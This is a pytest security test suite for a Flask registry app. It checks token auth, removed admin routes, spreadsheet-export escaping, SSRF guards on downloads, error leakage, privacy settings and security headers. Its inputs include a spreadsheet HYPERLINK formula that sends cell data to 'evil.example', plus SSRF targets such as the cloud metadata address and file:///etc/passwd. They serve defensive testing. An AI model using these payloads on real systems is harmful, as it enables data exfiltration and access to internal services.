import importlib
import io
import os
import sys
import threading
from unittest import mock

import pytest
from flask import url_for
from openpyxl import load_workbook

from cache_registry.api.commands import stdout_redirect
from cache_registry.app import create_app
from cache_registry.sync.auth import MissingCredentials, get_auth
from cache_registry.sync.utils import _get_model
from instance.settings import FGAS

from testsuite import factories
from testsuite.conftest import TEST_CONFIG

# Package-level names shadow these modules (`stocks` command, `utils`).
stocks = importlib.import_module("cache_registry.sync.commands.stocks")
sync_utils = importlib.import_module("cache_registry.sync.utils")

FORMULA = '=HYPERLINK("http://evil.example/?"&A1,"click")'


@pytest.mark.parametrize(
    "endpoint, kwargs",
    [
        ("api.company-list", {"domain": FGAS}),
        ("misc.export-company-list", {"domain": FGAS}),
        ("misc.export-user-list", {"domain": FGAS}),
        ("misc.export-user-list-json", {"domain": FGAS}),
        ("misc.settings", {}),
        ("misc.crashme", {}),
        ("misc.log-check_sync", {"domain": FGAS}),
        ("healthz", {}),
    ],
)
def test_endpoints_require_token(anonymous_client, endpoint, kwargs):
    resp = anonymous_client.get(url_for(endpoint, **kwargs), expect_errors=True)
    assert resp.status_code == 401


def test_healthz_with_token(client):
    assert client.get(url_for("healthz")).json == {"status": "ok"}


def test_debug_noneu_endpoint_removed(client):
    assert client.get("/sync/fgases_debug_noneu", expect_errors=True).status_code == 404


def test_empty_api_token_rejects_everything(app, anonymous_client):
    app.config["API_TOKEN"] = ""
    resp = anonymous_client.get(
        url_for("api.company-list", domain=FGAS), expect_errors=True
    )
    assert resp.status_code == 401
    resp = anonymous_client.get(
        url_for("api.company-list", domain=FGAS),
        headers={"Authorization": ""},
        expect_errors=True,
    )
    assert resp.status_code == 401


def test_admin_removed(client):
    assert client.get("/admin/", expect_errors=True).status_code == 404


def test_get_model_rejects_non_models():
    assert _get_model("Type").__tablename__
    for name in ("__import__", "db", "os", "Nope"):
        with pytest.raises(ValueError):
            _get_model(name)


def test_stdout_redirect_is_per_thread():
    other_thread_done = threading.Event()
    captured_other = io.StringIO()

    def other():
        with stdout_redirect(captured_other):
            print("other thread")
        other_thread_done.set()

    with stdout_redirect(io.StringIO()) as mine:
        thread = threading.Thread(target=other)
        thread.start()
        thread.join()
        print("main thread")
    assert other_thread_done.is_set()
    assert mine.getvalue() == "main thread\n"
    assert captured_other.getvalue() == "other thread\n"
    # Output outside a redirect goes to the real stream again.
    assert sys.stdout._target() is not mine


def _xlsx_rows(resp):
    wb = load_workbook(io.BytesIO(resp.body))
    return list(wb.worksheets[0].rows)


def test_company_export_keeps_formulas_as_text(client):
    undertaking = factories.UndertakingFactory(name=FORMULA)
    resp = client.get(url_for("misc.export-company-list", domain=undertaking.domain))
    cell = _xlsx_rows(resp)[1][2]
    assert cell.value == FORMULA
    assert cell.data_type == "s"


def test_user_export_keeps_formulas_as_text(client):
    undertaking = factories.UndertakingFactory(domain=FGAS)
    user = factories.UserFactory(username="u1", first_name=FORMULA, email="@SUM(1)")
    undertaking.contact_persons.append(user)
    resp = client.get(url_for("misc.export-user-list", domain=FGAS))
    row = _xlsx_rows(resp)[1]
    assert row[3].value == FORMULA and row[3].data_type == "s"
    assert row[5].value == "@SUM(1)" and row[5].data_type == "s"


def test_sync_errors_do_not_leak_exception_details(client, app):
    app.config["STOCKS_API_URL"] = "http://internal.example/secret-path"
    with mock.patch.object(
        stocks.requests, "get", side_effect=RuntimeError("secret-path details")
    ):
        resp = client.get(url_for("api.sync-stocks"))
    assert resp.json["success"] is False
    assert "secret-path" not in resp.json["message"]
    assert "RuntimeError" not in resp.json["message"]


def _response(status=200, content=b"", location=None):
    resp = mock.Mock(status_code=status, content=content, headers={})
    resp.is_redirect = location is not None
    if location:
        resp.headers["Location"] = location
    return resp


API_URL = "https://stocks.example/api?x=1"


@pytest.mark.parametrize(
    "href",
    [
        "http://127.0.0.1/admin",
        "http://169.254.169.254/latest/meta-data/",
        "file:///etc/passwd",
        "https://stocks.example.evil.test/data.zip",
    ],
)
def test_stock_download_rejects_other_hosts(app, href):
    with mock.patch.object(stocks.requests, "get") as get:
        with pytest.raises(ValueError):
            stocks.download_stocks_file(API_URL, href, True)
    get.assert_not_called()


def test_stock_download_allows_api_host_and_relative_links(app):
    with mock.patch.object(
        stocks.requests, "get", return_value=_response(content=b"zip")
    ) as get:
        assert stocks.download_stocks_file(API_URL, "/files/data.zip", True) == b"zip"
    assert get.call_args.args[0] == "https://stocks.example/files/data.zip"
    assert get.call_args.kwargs["allow_redirects"] is False


def test_stock_download_checks_redirect_targets(app):
    with mock.patch.object(
        stocks.requests,
        "get",
        return_value=_response(302, location="http://10.0.0.5/internal"),
    ) as get:
        with pytest.raises(ValueError):
            stocks.download_stocks_file(API_URL, "/files/data.zip", True)
    assert get.call_count == 1


def test_stock_download_extra_hosts(app):
    app.config["STOCKS_DOWNLOAD_HOSTS"] = "files.example, cdn.example"
    with mock.patch.object(
        stocks.requests, "get", return_value=_response(content=b"zip")
    ):
        url = "https://cdn.example/data.zip"
        assert stocks.download_stocks_file(API_URL, url, True) == b"zip"


def test_sentry_does_not_collect_personal_data():
    import sentry_sdk

    try:
        create_app(dict(TEST_CONFIG, SENTRY_DSN="https://key@sentry.example/1"))
        client = sentry_sdk.get_client()
        assert client.is_active()
        assert "flask" in client.integrations
        collection = client.options["data_collection"]
        assert collection["user_info"] is False
        assert collection["http_bodies"] == []
        assert collection["cookies"]["mode"] == "off"
        assert collection["url_query_params"]["mode"] == "off"
        assert collection["database_query_data"] is False
    finally:
        sentry_sdk.init(dsn=None)


def test_entrypoint_never_starts_debug_server():
    # In the repository it is next to testsuite/, in the image it is in /bin.
    repo_copy = os.path.join(os.path.dirname(__file__), "..", "docker-entrypoint.sh")
    path = repo_copy if os.path.exists(repo_copy) else "/bin/docker-entrypoint.sh"
    with open(path) as f:
        entrypoint = f.read()
    assert "flask run" not in entrypoint


def test_upstream_requests_have_timeouts(app):
    response = mock.Mock(status_code=200, headers={})
    response.json.return_value = []
    with mock.patch.object(sync_utils.requests, "get", return_value=response) as get:
        sync_utils.get_response("https://api.example/x", {})
    connect, read = get.call_args.kwargs["timeout"]
    assert connect and read == 300


@pytest.mark.parametrize("missing", ["API_USER", "API_PASSWORD"])
def test_get_auth_requires_credentials(app, missing):
    app.config[missing] = ""
    with pytest.raises(MissingCredentials):
        get_auth("API_USER", "API_PASSWORD")


def test_upload_size_limit(client, app):
    app.config["MAX_CONTENT_LENGTH"] = 1024
    resp = client.post(
        url_for("api.patches-import"),
        upload_files=[("file", "patches.json", b"{}" + b" " * 2048)],
        expect_errors=True,
    )
    assert resp.status_code == 413


def test_security_headers(client):
    resp = client.get(url_for("healthz"))
    assert resp.headers["Cache-Control"] == "no-store"
    assert resp.headers["X-Content-Type-Options"] == "nosniff"


def test_multiple_api_tokens_for_rotation(app, anonymous_client):
    app.config["API_TOKEN"] = "old-token, new-token"
    url = url_for("healthz")
    for token in ("old-token", "new-token"):
        resp = anonymous_client.get(url, headers={"Authorization": token})
        assert resp.status_code == 200
    for token in ("", "old-token, new-token", "other"):
        resp = anonymous_client.get(
            url, headers={"Authorization": token}, expect_errors=True
        )
        assert resp.status_code == 401
